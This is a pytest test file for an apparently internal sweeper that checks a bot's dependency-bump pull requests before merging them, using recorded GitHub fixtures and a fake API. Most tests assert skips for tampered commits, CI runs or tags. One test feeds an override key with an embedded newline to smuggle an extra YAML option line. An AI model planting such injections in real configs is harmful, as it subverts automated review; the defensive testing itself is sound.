"""YAADGAAR 442 (c). What `sweep.py` asserts before it merges or refreshes.

THE FIXTURES ARE RECORDED, NOT INVENTED. `fixtures/sweep/*.json` hold the
GitHub API responses `sweep.py` reads, captured read-only on 2026-10-28 for
three real adoption pull requests, keyed by the exact path `sweep.py` requests,
and trimmed to the fields it reads:

    store-45   the merge baseline (rust-lib, v1.37.1 -> v1.38.2)
    chart-75   a second merge baseline (chart, v1.37.0 -> v1.38.2)
    yadgar-98  the refresh baseline: BEHIND its base by two commits, and the
               base did not touch `.pre-commit-config.yaml`

store#45 and chart#75 were merged by hand while this was built. Each fixture's
`__about__.normalised` lists every field turned back into the open, green state
the pull request had before that merge: state, merged, merged_at,
merge_commit_sha, mergeable, mergeable_state, the merged/closed/
head_ref_deleted timeline events, and the base branch ref (moved by the merge
back to the pull request's `base.sha`). Nothing else was edited.

EVERY RED TEST CHANGES ONE FIELD of a green baseline and expects a SKIP whose
reason names the condition that failed. `test_the_baselines_are_green` is what
makes that meaningful: if trimming had dropped a field the predicate reads, the
baseline itself would skip.

Run: python3 -m pytest scripts/tests/ -q
"""

import base64
import copy
import datetime
import hashlib
import json
import re
import sys
from pathlib import Path

import pytest
import yaml

REPO = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO / "scripts"))

import fan_out  # noqa: E402
import sweep  # noqa: E402
from repin import Refusal  # noqa: E402

FIXTURES = Path(__file__).resolve().parent / "fixtures" / "sweep"
WORKFLOW = REPO / ".github" / "workflows" / "sweep.yaml"
SCRIPT = REPO / "scripts" / "sweep.py"
CLASSES_TEXT = (REPO / "classes.json").read_text()
NOW = datetime.datetime(2026, 10, 30, 12, 0, tzinfo=datetime.timezone.utc)
OWNER = "yadgarhq"
BOT, DEPENDABOT, WEB_FLOW = 324366854, 49699333, 19864447


def classes(**sweep_overrides):
    data = sweep.load(CLASSES_TEXT)
    data["sweep"].update(sweep_overrides)
    return data


# --------------------------------------------------------------------------
# the fake API
# --------------------------------------------------------------------------


class Fake:
    """Answers `get` from a recorded dict; records every write; never reaches GitHub."""

    def __init__(self, data, writes=None, refuse_merge=None, refuse_rerun=None, rerun_noop=False,
                 rerun_lag=0, refuse_update=None):
        self.data = data
        self.refuse_update = refuse_update
        self.writes = [] if writes is None else writes
        self.refuse_merge = refuse_merge
        self.refuse_rerun = refuse_rerun
        self.rerun_noop = rerun_noop
        self.rerun_lag = rerun_lag  # (d): reads that still show attempt 1 after the rerun
        self.reads = []

    def get(self, path, fresh=False):
        self.reads.append(path)
        if path not in self.data:
            raise Refusal(f"gh api {path}: HTTP 404")
        got = copy.deepcopy(self.data[path])
        if isinstance(got, dict) and got.pop("__lag__", 0) > 0:
            self.data[path]["__lag__"] -= 1
            got["run_attempt"] = 1
        return got

    def graphql_threads(self, owner, name, n):
        return copy.deepcopy(self.data["graphql"])

    def merge_pr(self, owner, name, n, head, title, message):
        self.writes.append(("merge", owner, name, n,
                            {"merge_method": "squash", "sha": head,
                             "commit_title": title, "commit_message": message}))
        if self.refuse_merge:
            raise Refusal(f"gh api merge: {self.refuse_merge}")
        pr = self.data[f"repos/{owner}/{name}/pulls/{n}"]
        pr.update(merged=True, state="closed", merge_commit_sha="f" * 40)

    def update_branch(self, owner, name, n, head):
        self.writes.append(("update_branch", owner, name, n, {"expected_head_sha": head}))
        if self.refuse_update:
            raise Refusal(f"gh api update-branch: {self.refuse_update}")

    def rewrite_branch(self, owner, name, branch, parent, path, text, message, exists,
                       expect=None):
        self.writes.append(("rewrite", owner, name, branch, parent, path, text, message, exists,
                            expect))

    def delete_branch(self, owner, name, branch):
        self.writes.append(("delete", owner, name, branch))

    def rerun_run(self, owner, name, run):
        self.writes.append(("rerun", owner, name, run))
        if self.refuse_rerun:
            raise Refusal(f"gh api rerun: {self.refuse_rerun}")
        self.data[f"repos/{owner}/{name}/actions/runs/{run}"] = {
            "id": run, "run_attempt": 1 if self.rerun_noop else 2, "status": "queued",
            "__lag__": self.rerun_lag}


class Case:
    """One fixture, with named handles on the responses tests change."""

    def __init__(self, name):
        self.data = json.loads((FIXTURES / f"{name}.json").read_text())
        self.data.pop("__about__")
        repo, n = name.rsplit("-", 1)
        self.repo, self.n = repo, int(n)
        self.r = f"repos/{OWNER}/{repo}"
        self.pr = self.data[f"{self.r}/pulls/{self.n}"]
        self.head = self.pr["head"]["sha"]
        self.tip = self.one(rf"^{self.r}/git/ref/heads/")["object"]["sha"]
        self.data[f"{self.r}/git/ref/heads/{fan_out.BRANCH}"] = {
            "ref": f"refs/heads/{fan_out.BRANCH}", "object": {"sha": self.head, "type": "commit"}}
        for status in ("in_progress", "queued"):  # `act` asks again (yaadgaar 470)
            self.data[f"repos/{OWNER}/actions/actions/workflows/fan-out.yaml/runs?status={status}"] = {
                "total_count": 0}

    def one(self, pattern):
        hits = [v for k, v in self.data.items() if re.search(pattern, k)]
        assert len(hits) == 1, pattern
        return hits[0]

    @property
    def meta(self):
        return self.data[self.r]

    @property
    def commit(self):
        return self.data[f"{self.r}/commits/{self.head}"]

    @property
    def commits(self):
        return self.data[f"{self.r}/pulls/{self.n}/commits?per_page=100"]

    @property
    def timeline(self):
        return self.data[f"{self.r}/issues/{self.n}/timeline?per_page=100"]

    @property
    def reviews(self):
        return self.data[f"{self.r}/pulls/{self.n}/reviews?per_page=100"]

    @property
    def compare(self):
        return self.data[f"{self.r}/compare/{self.tip}...{self.head}"]

    @property
    def checks(self):
        return self.data[f"{self.r}/commits/{self.head}/check-runs?per_page=100"]

    def check(self, name):
        hits = [c for c in self.checks["check_runs"] if c["name"] == name]
        assert len(hits) == 1
        return hits[0]

    @property
    def run(self):
        hits = [r for r in self.data[f"{self.r}/actions/runs?head_sha={self.head}&per_page=100"]
                ["workflow_runs"] if r["path"] == sweep.CI_WORKFLOW]
        assert len(hits) == 1
        return hits[0]

    @property
    def runs(self):
        return self.data[f"{self.r}/actions/runs?head_sha={self.head}&per_page=100"]

    def tree(self, commit):
        return self.data[f"{self.r}/git/trees/{commit}"]

    def entry(self, commit):
        return [e for e in self.tree(commit)["tree"] if e["path"] == ".pre-commit-config.yaml"][0]

    def text(self, commit):
        blob = self.data[f"{self.r}/git/blobs/{self.entry(commit)['sha']}"]
        return base64.b64decode(blob["content"]).decode()

    def set_text(self, commit, text):
        """A new blob for `commit`'s config, so a base and head that shared one do not alias."""
        sha = hashlib.sha1(f"{commit}\0{text}".encode()).hexdigest()
        self.entry(commit)["sha"] = sha
        self.data[f"{self.r}/git/blobs/{sha}"] = {
            "sha": sha, "encoding": "base64", "content": base64.b64encode(text.encode()).decode()}

    @property
    def tag_commit(self):
        ref = self.data["repos/yadgarhq/actions/git/ref/tags/v1.38.2"]["object"]
        return self.data[f"repos/yadgarhq/actions/git/tags/{ref['sha']}"]["object"]["sha"]

    def judge(self, cfg=None, now=NOW):
        return sweep.judge(Fake(self.data), OWNER, self.repo, self.n, cfg or classes(), now)


def merge_case():
    return Case("store-45")


def skipped(case, code, cfg=None, now=None):
    got = case.judge(cfg) if now is None else case.judge(cfg, now)
    assert got["action"] == "skip", got
    assert got["reason"].startswith(code), got["reason"]
    return got


# --------------------------------------------------------------------------
# the baselines
# --------------------------------------------------------------------------


@pytest.mark.parametrize("name", ["store-45", "chart-75"])
def test_the_baselines_are_green(name):
    got = Case(name).judge()
    assert got["action"] == "merge", got


def test_the_behind_baseline_refreshes_onto_the_base_tip():
    case = Case("yadgar-98")
    got = case.judge()
    assert got["action"] == "refresh", got
    assert got["tip"] == case.tip
    assert got["text"] == case.text(case.head)


def test_the_behind_baseline_really_is_behind():
    case = Case("yadgar-98")
    assert case.compare["status"] == "diverged" and case.compare["behind_by"] == 2
    assert case.text(case.tip) == case.text(case.compare["merge_base_commit"]["sha"])


# --------------------------------------------------------------------------
# R: the repository and the mode
# --------------------------------------------------------------------------


@pytest.mark.parametrize("change, code", [
    (lambda m: m.update(private=True), "R1"),
    (lambda m: m.pop("private"), "unexpected API shape"),
    (lambda m: m.update(visibility="internal"), "R1"),
    (lambda m: m.pop("visibility"), "unexpected API shape"),
    (lambda m: m.update(archived=True), "R3"),
    (lambda m: m.update(disabled=True), "R3"),
    (lambda m: m.update(fork=True), "R3"),
    (lambda m: m.update(owner={"login": "someone"}), "R3"),
    (lambda m: m.update(name="bad name"), "R3"),
    (lambda m: m.update(topics=["yadgar-class-rust-lib", "yadgar-class-chart"]), "R3"),
    (lambda m: m.update(topics=[]), "R3"),
    (lambda m: m.update(topics=["yadgar-class-nope"]), "R3"),
])
def test_a_repository_that_is_not_a_public_consumer_is_skipped(change, code):
    case = merge_case()
    change(case.meta)
    skipped(case, code)


def test_an_excluded_repository_is_skipped():
    skipped(merge_case(), "R2: excluded", classes(exclude={"store": "a reason"}))


def test_the_producer_is_skipped():
    case = merge_case()
    case.meta["name"] = "actions"
    skipped(case, "R2: exempt")


def test_the_shipped_exclusions_are_docs_and_argocd_verify_with_reasons():
    shipped = sweep.load(CLASSES_TEXT)["sweep"]
    assert set(shipped["exclude"]) == {"docs", "argocd-verify"}
    assert all(reason.strip() for reason in shipped["exclude"].values())


@pytest.mark.parametrize("event, dry_run, ref, armed, live", [
    ("schedule", "", "refs/heads/main", True, True),
    ("workflow_dispatch", "false", "refs/heads/main", True, True),
    ("workflow_dispatch", "true", "refs/heads/main", True, False),
    ("workflow_dispatch", "", "refs/heads/main", True, False),
    ("schedule", "", "refs/heads/main", False, False),
    ("schedule", "", "refs/heads/main", "true", False),
    ("schedule", "", "refs/heads/main", 1, False),
    ("push", "false", "refs/heads/main", True, False),
    ("pull_request", "false", "refs/heads/main", True, False),
    ("workflow_dispatch", "false", "refs/heads/feature", True, False),
    ("schedule", "", "refs/tags/v1.0.0", True, False),
])
def test_only_an_armed_run_from_main_is_live(event, dry_run, ref, armed, live):
    assert sweep.is_live(event, dry_run, ref, armed) is live


# --------------------------------------------------------------------------
# P: the pull request
# --------------------------------------------------------------------------


@pytest.mark.parametrize("change, code", [
    (lambda p: p["user"].update(id=DEPENDABOT), "P1"),
    (lambda p: p["user"].update(id=str(BOT)), "P1"),
    (lambda p: p["user"].update(type="User"), "P1"),
    (lambda p: p["head"].update(ref="actions-adopt-x"), "P2"),
    (lambda p: p["head"]["repo"].update(full_name="someone/store"), "P2"),
    (lambda p: p["base"].update(ref="release"), "P3"),
    (lambda p: p.update(draft=True), "P3"),
    (lambda p: p.update(locked=True), "P3"),
    (lambda p: p.update(state="closed"), "P3"),
    (lambda p: p.update(labels=[{"name": "no-auto-merge"}]), "P4"),
    (lambda p: p.update(title="chore(deps): reorder yadgarhq/actions hooks (v1.38.2)"), "P6"),
    (lambda p: p.update(title=p["title"] + " "), "P6"),
    (lambda p: p.update(body=p["body"] + "\n- fix: x\n"), "P7"),
    (lambda p: p.update(body=p["body"].replace(
        "## Changelog\n",
        "## Changelog\n\n- fix(sweep): a bullet long enough that the hard wrap at seventy\n"
        "  two columns breaks it onto a second line here\n")), "P7"),
    (lambda p: p.update(mergeable=None), "U3"),
    (lambda p: p.update(mergeable="true"), "U3"),
    (lambda p: p["base"].update(sha="0" * 40), "U2"),
])
def test_a_pull_request_that_is_not_the_bots_clean_bump_is_skipped(change, code):
    case = merge_case()
    change(case.pr)
    skipped(case, code)


def test_a_change_request_is_skipped():
    case = merge_case()
    case.reviews.append({"state": "CHANGES_REQUESTED", "user": {"id": 1}})
    skipped(case, "P5")


def test_an_unresolved_thread_is_skipped():
    case = merge_case()
    threads = case.data["graphql"]["data"]["repository"]["pullRequest"]["reviewThreads"]
    threads.update(totalCount=1, nodes=[{"isResolved": False}])
    skipped(case, "P5")


def test_review_threads_not_read_in_full_are_skipped():
    case = merge_case()
    threads = case.data["graphql"]["data"]["repository"]["pullRequest"]["reviewThreads"]
    threads.update(totalCount=101)
    skipped(case, "P5")


def test_a_title_whose_target_is_not_the_diffs_is_skipped():
    case = merge_case()
    title = case.pr["title"].replace("to v1.38.2", "to v1.38.3")
    case.pr["title"] = title
    case.commit["commit"]["message"] = title
    skipped(case, "P6")


# --------------------------------------------------------------------------
# K: the commits
# --------------------------------------------------------------------------


@pytest.mark.parametrize("change, code", [
    (lambda c: c.commits.append({"sha": "a" * 40}), "K1"),
    (lambda c: c.commits[0].update(sha="a" * 40), "K1"),
    (lambda c: c.commit["commit"]["verification"].update(verified=False), "K2"),
    (lambda c: c.commit["author"].update(id=DEPENDABOT), "K2"),
    (lambda c: c.commit["author"].update(type="User"), "K2"),
    (lambda c: c.commit["committer"].update(id=12345, type="User"), "K2"),
    (lambda c: c.commit["committer"].update(id=BOT, type="Bot"), "K2"),
    (lambda c: c.commit.update(sha="a" * 40), "K2"),
    (lambda c: c.commit["commit"].update(message="chore(deps): something else"), "K3"),
    (lambda c: c.commit["commit"].update(
        message="chore(deps): bump yadgarhq/actions hooks from v1.0.0 to v1.38.2"), "K3"),
    (lambda c: c.timeline.append({"event": "head_ref_force_pushed", "actor": {"id": 12345},
                                  "created_at": "2026-10-28T12:00:00Z"}), "K4"),
])
def test_commits_that_are_not_the_bots_one_commit_are_skipped(change, code):
    case = merge_case()
    change(case)
    skipped(case, code)


def test_a_bot_force_push_is_accepted():
    case = merge_case()
    case.timeline.append({"event": "head_ref_force_pushed", "actor": {"id": BOT},
                          "created_at": "2026-10-28T12:00:00Z"})
    assert case.judge()["action"] == "merge"


def test_a_full_timeline_page_is_skipped_as_maybe_truncated():
    case = merge_case()
    case.timeline.extend({"event": "labeled"} for _ in range(100))
    skipped(case, "timeline has")


# --------------------------------------------------------------------------
# C: the diff
# --------------------------------------------------------------------------


def edit_head(case, old, new, count=1):
    text = case.text(case.head)
    assert text.count(old) == count, old
    case.set_text(case.head, text.replace(old, new))


def edit_both(case, old, new):
    for commit in (case.tip, case.head):
        text = case.text(commit)
        assert text.count(old) == 1, old
        case.set_text(commit, text.replace(old, new))


@pytest.mark.parametrize("change, code", [
    (lambda c: c.compare["files"].append(dict(c.compare["files"][0], filename="README.md")), "C1"),
    (lambda c: c.compare["files"][0].update(previous_filename="old.yaml"), "C1"),
    (lambda c: c.compare["files"][0].update(status="added"), "C1"),
    (lambda c: c.compare["files"][0].update(status="removed"), "C1"),
    (lambda c: c.compare["files"][0].pop("patch"), "C1"),
    (lambda c: c.compare["files"].extend(dict(c.compare["files"][0]) for _ in range(300)), "C1"),
    (lambda c: c.compare.update(ahead_by=2, total_commits=2), "C1"),
    (lambda c: c.compare.update(ahead_by=2), "C1"),
    (lambda c: c.compare.update(total_commits=2), "C1"),
    (lambda c: c.compare["files"][0].update(
        patch="@@ -1 +1 @@\n-    rev: v1.0.0\n+    rev: v1.0.1"), "C1"),
    (lambda c: c.compare.update(status="ahead", behind_by=1), "U1"),
    (lambda c: c.compare.update(status="identical"), "U1"),
    (lambda c: c.entry(c.head).update(mode="100755"), "C1"),
    (lambda c: c.tree(c.head).update(truncated=True), "C1"),
])
def test_a_compare_that_is_not_one_config_file_is_skipped(change, code):
    case = merge_case()
    change(case)
    skipped(case, code)


@pytest.mark.parametrize("old, new, code", [
    ("      - id: gitleaks\n", "      - id: gitleaks2\n", "C2"),
    ("    rev: v1.38.2\n", "    rev: v1.38.2\n  # extra\n", "C2"),
    ("    rev: v1.38.2\n", "    rev: v1.37.0\n", "C2"),
    ("    rev: v1.38.2\n", "    rev: v1.37.1\n", "C2"),
    ("    rev: v1.38.2\n", "    rev: v1.38.2-rc1\n", "C2"),
    ("    rev: v1.38.2\n", "    rev: v1.38.2\r\n", "C2"),
])
def test_a_head_config_outside_the_class_is_skipped(old, new, code):
    case = merge_case()
    edit_head(case, old, new)
    skipped(case, code)


def test_a_rev_outside_the_actions_block_is_skipped():
    case = merge_case()
    text = case.text(case.head).replace("    rev: v1.38.2\n", "    rev: v1.37.1\n")
    text = text.replace("    rev: v5.0.0\n", "    rev: v5.0.1\n")
    case.set_text(case.head, text)
    skipped(case, "C2")


def test_two_lines_differing_is_skipped():
    case = merge_case()
    edit_head(case, "      - id: check-yaml\n", "      - id: check-yml\n")
    skipped(case, "C2")


def test_a_duplicate_yaml_key_is_skipped():
    case = merge_case()
    edit_both(case, "repos:\n", "fail_fast: false\nfail_fast: false\nrepos:\n")
    skipped(case, "C4")


def test_two_actions_blocks_are_skipped():
    case = merge_case()
    extra = "  - repo: https://github.com/yadgarhq/actions\n    rev: v1.0.0\n    hooks: []\n"
    edit_both(case, "repos:\n", "repos:\n" + extra)
    skipped(case, "C4")


# --------------------------------------------------------------------------
# C5: an adoption pull request that adds or removes a class hook (yaadgaar 1563)
# --------------------------------------------------------------------------


def tag_classes(case, hooks):
    """classes.json as the sweeper reads it at the tag commit: `case`'s class
    carrying exactly `hooks`, and `store` with no override."""
    data = json.loads(CLASSES_TEXT)
    cls = fan_out.class_of(case.meta["topics"], data["topic_prefix"])[0]
    data["classes"][cls]["hooks"] = hooks
    data["overrides"].pop(case.repo, None)
    return data


def put_tag_classes(case, data):
    text = json.dumps(data, indent=2) + "\n"
    case.data[f"repos/{OWNER}/actions/contents/classes.json?ref={case.tag_commit}"] = {
        "type": "file", "encoding": "base64", "path": "classes.json",
        "content": base64.b64encode(text.encode()).decode()}


def base_hooks(text):
    return [dict(id=u.id, **u.opts) for u in fan_out.parse(text).units]


def rendered_case(name="store-45", change=lambda hooks: hooks + [{"id": "chart-required-defaults"}],
                  base_commit=None):
    """A green adoption case whose head is the class at the tag, rendered on
    the base by the fan-out's own `render`, with a class hook added (default)."""
    case = Case(name)
    base = base_commit or case.tip
    text = case.text(base)
    data = tag_classes(case, change(base_hooks(text)))
    put_tag_classes(case, data)
    cls = fan_out.class_of(case.meta["topics"], data["topic_prefix"])[0]
    head = fan_out.render(text, fan_out.expected_hooks(data, cls, case.repo), "v1.38.2")
    case.set_text(case.head, head)
    minus = sum(1 for a in text.splitlines() if a not in head.splitlines())
    plus = sum(1 for a in head.splitlines() if a not in text.splitlines())
    case.compare["files"][0].update(additions=plus, deletions=minus, changes=plus + minus,
                                    patch="@@ rendered @@")
    return case, data


def test_an_adoption_that_adds_a_class_hook_merges():
    case, _ = rendered_case()
    assert "chart-required-defaults" in case.text(case.head)
    got = case.judge()
    assert got["action"] == "merge", got


def test_an_adoption_that_removes_a_class_hook_merges():
    case, _ = rendered_case(change=lambda hooks: hooks[:-1])
    got = case.judge()
    assert got["action"] == "merge", got


def test_a_behind_adoption_that_adds_a_class_hook_refreshes():
    merge_base = Case("yadgar-98").compare["merge_base_commit"]["sha"]
    case, _ = rendered_case("yadgar-98", base_commit=merge_base)
    got = case.judge()
    assert got["action"] == "refresh", got
    assert got["text"] == case.text(case.head)


def test_a_hand_edited_extra_line_on_a_rendered_adoption_is_skipped():
    case, _ = rendered_case()
    case.set_text(case.head, case.text(case.head) + "# hand edit\n")
    got = skipped(case, "C")
    assert "C5" in got["reason"]


def test_a_head_rendered_from_another_class_is_skipped():
    # The title claims v1.38.2; the head is the `chart` class rendered on the base.
    case, data = rendered_case()
    text = case.text(case.tip)
    other = fan_out.render(text, fan_out.expected_hooks(data, "chart", case.repo), "v1.38.2")
    assert other != case.text(case.head)
    case.set_text(case.head, other)
    got = skipped(case, "C")
    assert "C5" in got["reason"]


def test_the_class_comes_from_the_tag_not_from_the_sweepers_own_classes():
    # The head adds a hook the sweeper's main classes.json names, but the
    # classes.json at the tag the title claims does not: refused.
    case, data = rendered_case()
    cls = fan_out.class_of(case.meta["topics"], data["topic_prefix"])[0]
    main = classes()
    main["classes"][cls]["hooks"] = data["classes"][cls]["hooks"]
    main["overrides"].pop(case.repo, None)
    put_tag_classes(case, tag_classes(case, base_hooks(case.text(case.tip))))
    got = sweep.judge(Fake(case.data), OWNER, case.repo, case.n, main, NOW)
    assert got["action"] == "skip", got
    assert "C5" in got["reason"]


def test_a_rendered_adoption_whose_base_rev_is_not_the_titles_is_skipped():
    case, _ = rendered_case()
    case.pr["title"] = case.pr["title"].replace("from v1.37.1", "from v1.37.0")
    message = case.commit["commit"]["message"]
    case.commit["commit"]["message"] = message.replace("from v1.37.1", "from v1.37.0", 1)
    got = skipped(case, "C")
    assert "P6" in got["reason"]


def test_a_rendered_adoption_with_no_classes_json_at_the_tag_is_skipped():
    case, _ = rendered_case()
    del case.data[f"repos/{OWNER}/actions/contents/classes.json?ref={case.tag_commit}"]
    got = skipped(case, "C")
    assert "C5" in got["reason"]


def with_override(case, data, hook_id, opts):
    """`data` with an override for `case.repo` on `hook_id`, and the head rendered from it."""
    data = json.loads(json.dumps(data))
    data["overrides"][case.repo] = {hook_id: opts}
    cls = fan_out.class_of(case.meta["topics"], data["topic_prefix"])[0]
    head = fan_out.render(case.text(case.tip), fan_out.expected_hooks(data, cls, case.repo),
                          "v1.38.2")
    case.set_text(case.head, head)
    return data


def test_an_override_at_the_tag_is_rendered_and_merges():
    case, data = rendered_case()
    put_tag_classes(case, with_override(case, data, "chart-required-defaults",
                                        {"args": ["--strict"]}))
    got = case.judge()
    assert got["action"] == "merge", got


def test_an_override_the_tag_does_not_carry_is_skipped_even_if_main_does():
    case, data = rendered_case()
    overridden = with_override(case, data, "chart-required-defaults", {"args": ["--strict"]})
    main = classes()
    cls = fan_out.class_of(case.meta["topics"], data["topic_prefix"])[0]
    main["classes"][cls] = overridden["classes"][cls]
    main["overrides"] = overridden["overrides"]
    got = sweep.judge(Fake(case.data), OWNER, case.repo, case.n, main, NOW)
    assert got["action"] == "skip", got
    assert "C5" in got["reason"]


def test_a_rendered_adoption_that_moves_back_is_skipped():
    case, data = rendered_case()
    title = case.pr["title"].replace("from v1.37.1 to v1.38.2", "from v1.38.2 to v1.37.1")
    case.pr["title"] = title
    case.commit["commit"]["message"] = title
    text = case.text(case.tip).replace("    rev: v1.37.1\n", "    rev: v1.38.2\n")
    case.set_text(case.tip, text)
    cls = fan_out.class_of(case.meta["topics"], data["topic_prefix"])[0]
    case.set_text(case.head, fan_out.render(text, fan_out.expected_hooks(data, cls, case.repo),
                                            "v1.37.1"))
    case.data[f"repos/{OWNER}/actions/git/ref/tags/v1.37.1"] = case.data[
        f"repos/{OWNER}/actions/git/ref/tags/v1.38.2"]
    got = skipped(case, "C")
    assert "does not move forward" in got["reason"]


def test_an_unreadable_classes_json_at_the_tag_is_a_c5_skip():
    case, _ = rendered_case()
    case.data[f"repos/{OWNER}/actions/contents/classes.json?ref={case.tag_commit}"][
        "content"] = base64.b64encode(b"{not json").decode()
    got = skipped(case, "C")
    assert "C5" in got["reason"]
    assert not got["reason"].startswith("error:")


@pytest.mark.parametrize("shape", [
    "overrides-a-list", "repo-entry-a-list", "hook-entry-a-number",
    "hook-entry-a-string", "hook-entry-a-list-of-pairs"])
def test_a_malformed_override_at_the_tag_is_a_c5_skip_not_an_error(shape):
    # yaadgaar 1568: `overrides`, the repository's entry or one hook's entry
    # that is not an object must be a C5 skip, never an `error:` row.
    case, data = rendered_case()
    bad = json.loads(json.dumps(data))
    hook = "chart-required-defaults"
    bad["overrides"] = {
        "overrides-a-list": [],
        "repo-entry-a-list": {case.repo: [hook]},
        "hook-entry-a-number": {case.repo: {hook: 5}},
        "hook-entry-a-string": {case.repo: {hook: "ab"}},
        "hook-entry-a-list-of-pairs": {case.repo: {hook: [["args", ["x"]]]}},
    }[shape]
    put_tag_classes(case, bad)
    got = skipped(case, "C")
    assert "C5: classes.json at v1.38.2: `overrides`" in got["reason"], got["reason"]


def test_a_class_option_that_does_not_render_back_is_a_c5_skip():
    # An option key with a newline writes a second option line `render` never
    # meant; it parses back as two keys, not the class's one.
    case, data = rendered_case()
    bad = with_override(case, data, "chart-required-defaults", {"args": ["x"]})
    bad["overrides"][case.repo] = {"chart-required-defaults": {"args: [x]\n        files": "y"}}
    cls = fan_out.class_of(case.meta["topics"], bad["topic_prefix"])[0]
    case.set_text(case.head, fan_out.render(case.text(case.tip),
                                            fan_out.expected_hooks(bad, cls, case.repo), "v1.38.2"))
    put_tag_classes(case, bad)
    got = skipped(case, "C")
    assert "C5" in got["reason"]


def test_a_rendered_adoption_that_changes_a_second_file_is_skipped():
    case, _ = rendered_case()
    case.compare["files"].append(dict(case.compare["files"][0], filename="README.md"))
    skipped(case, "C1")


# --------------------------------------------------------------------------
# T: the target tag
# --------------------------------------------------------------------------


def test_a_missing_tag_is_skipped():
    case = merge_case()
    del case.data["repos/yadgarhq/actions/git/ref/tags/v1.38.2"]
    got = case.judge()
    assert got["action"] == "skip" and "404" in got["reason"]


@pytest.mark.parametrize("change, code", [
    (lambda c: c.data[f"repos/yadgarhq/actions/compare/{c.tag_commit}...main"].update(
        status="diverged", behind_by=3), "T3"),
    (lambda c: c.data[f"repos/yadgarhq/actions/compare/{c.tag_commit}...main"].update(
        status="behind"), "T3"),
    (lambda c: c.data.update({f"repos/yadgarhq/actions/commits/{c.tag_commit}/pulls": []}), "T4"),
    (lambda c: [p.update(merged_at=None)
                for p in c.data[f"repos/yadgarhq/actions/commits/{c.tag_commit}/pulls"]], "T4"),
    (lambda c: [p["base"].update(ref="develop")
                for p in c.data[f"repos/yadgarhq/actions/commits/{c.tag_commit}/pulls"]], "T4"),
    (lambda c: [p.update(merge_commit_sha="b" * 40)
                for p in c.data[f"repos/yadgarhq/actions/commits/{c.tag_commit}/pulls"]], "T4"),
    (lambda c: c.data[f"repos/yadgarhq/actions/commits/{c.tag_commit}/pulls"].append(
        dict(c.data[f"repos/yadgarhq/actions/commits/{c.tag_commit}/pulls"][0], number=1)), "T4"),
])
def test_a_tag_not_cut_on_main_by_one_merged_pull_request_is_skipped(change, code):
    case = merge_case()
    change(case)
    skipped(case, code)


def test_a_tag_younger_than_the_soak_is_skipped():
    case = merge_case()
    skipped(case, "T5", now=datetime.datetime(2026, 10, 28, 10, 10, tzinfo=datetime.timezone.utc))
    skipped(case, "T5", classes(soak_hours=1000))


def test_a_fractional_soak_compares_in_minutes():
    """ADR-1068: the soak is 0.5 h. v1.38.2's commit is 2026-10-28T10:00:07Z."""
    case = merge_case()
    half = classes(soak_hours=0.5)
    at = lambda h, m, s: datetime.datetime(2026, 10, 28, h, m, s, tzinfo=datetime.timezone.utc)  # noqa: E731
    skipped(case, "T5", half, now=at(10, 30, 6))
    assert case.judge(half, now=at(10, 30, 7))["action"] == "merge"


def test_a_tag_object_naming_a_tree_is_skipped():
    case = merge_case()
    ref = case.data["repos/yadgarhq/actions/git/ref/tags/v1.38.2"]["object"]
    case.data[f"repos/yadgarhq/actions/git/tags/{ref['sha']}"]["object"]["type"] = "tree"
    skipped(case, "T2")


# --------------------------------------------------------------------------
# V: CI on the exact head
# --------------------------------------------------------------------------


@pytest.mark.parametrize("change, code", [
    (lambda c: c.checks["check_runs"].remove(c.check("ci / passed")), "V1"),
    (lambda c: c.check("ci / passed").update(status="in_progress", conclusion=None), "V1"),
    (lambda c: c.checks["check_runs"].append(dict(c.check("ci / passed"), conclusion="failure")),
     "V1"),
    (lambda c: c.checks.update(total_count=c.checks["total_count"] + 1), "V1"),
    (lambda c: c.check("ci / passed")["app"].update(id=99), "V2"),
    (lambda c: c.check("ci / passed").update(head_sha="a" * 40), "V2"),
    (lambda c: c.run.update(path=".github/workflows/other.yaml"), "V2"),
    (lambda c: c.run.update(event="pull_request_target"), "V2"),
    (lambda c: c.run.update(event="push"), "V2"),
    (lambda c: c.run.update(head_sha="a" * 40), "V2"),
    (lambda c: c.run.update(head_branch="main"), "V2"),
    (lambda c: c.run.update(conclusion="failure"), "V2"),
    (lambda c: c.run.update(referenced_workflows=[w for w in c.run["referenced_workflows"]
                                                  if "ci-pr.yaml" not in w["path"]]), "V2"),
    (lambda c: [c.run["referenced_workflows"][0].update(sha="c" * 40), c.data.update({
        f"repos/yadgarhq/actions/compare/{'c' * 40}...main": {
            "status": "diverged", "ahead_by": 1, "behind_by": 1}})], "V2"),
    (lambda c: c.run.update(check_suite_id=1), "V2"),
    (lambda c: c.runs.update(total_count=c.runs["total_count"] + 1), "V2"),
    (lambda c: c.check("ci / precommit").update(conclusion="skipped"), "V3"),
    (lambda c: c.check("ci / precommit").update(conclusion="failure"), "V3"),
    (lambda c: c.check("ci / precommit")["check_suite"].update(id=1), "V3"),
])
def test_ci_that_is_not_this_heads_own_green_run_is_skipped(change, code):
    case = merge_case()
    change(case)
    skipped(case, code)


def test_a_green_status_with_no_check_run_is_not_enough():
    case = merge_case()
    case.checks["check_runs"].remove(case.check("ci / passed"))
    case.checks["total_count"] -= 1
    case.data[f"{case.r}/commits/{case.head}/status"] = {
        "state": "success", "statuses": [{"context": "ci / passed", "state": "success"}]}
    skipped(case, "V1")


# --------------------------------------------------------------------------
# the sweep, the plan, the merge
# --------------------------------------------------------------------------


def estate(*names):
    data, listing = {}, []
    for name in names:
        case = Case(name)
        data.update(case.data)
        listing.append({"name": case.repo, "topics": case.meta["topics"]})
        data[f"repos/{OWNER}/{case.repo}/pulls?head={OWNER}:actions-adopt&state=open&per_page=10"] = [
            {"number": case.n}]
    # `type=public` never lists a private repository: docs and argocd-verify are
    # absent here as they are from the real listing (yaadgaar 467).
    listing += [{"name": "actions", "topics": []}]
    data[f"orgs/{OWNER}/repos?type=public&per_page=100&page=1"] = listing
    # ADR-1106: every listed repository's open pull requests are read for bot
    # pull requests. None here, so the adoption rows are all there is.
    for m in listing:
        data.setdefault(f"repos/{OWNER}/{m['name']}/pulls?state=open&per_page=100", [])
    for status in ("in_progress", "queued"):
        data[f"repos/{OWNER}/actions/actions/workflows/fan-out.yaml/runs?status={status}"] = {
            "total_count": 0}
    return data


def test_the_sweep_plans_one_merge_and_every_refresh():
    rows, todo = sweep.sweep(Fake(estate("store-45", "chart-75", "yadgar-98")), OWNER,
                             classes(max_merges=1), NOW)
    by = {r["repo"]: r for r in rows}
    assert by["argocd-verify"]["reason"].startswith("R2: excluded: Private")
    assert "actions" not in by  # no class topic, so not a consumer
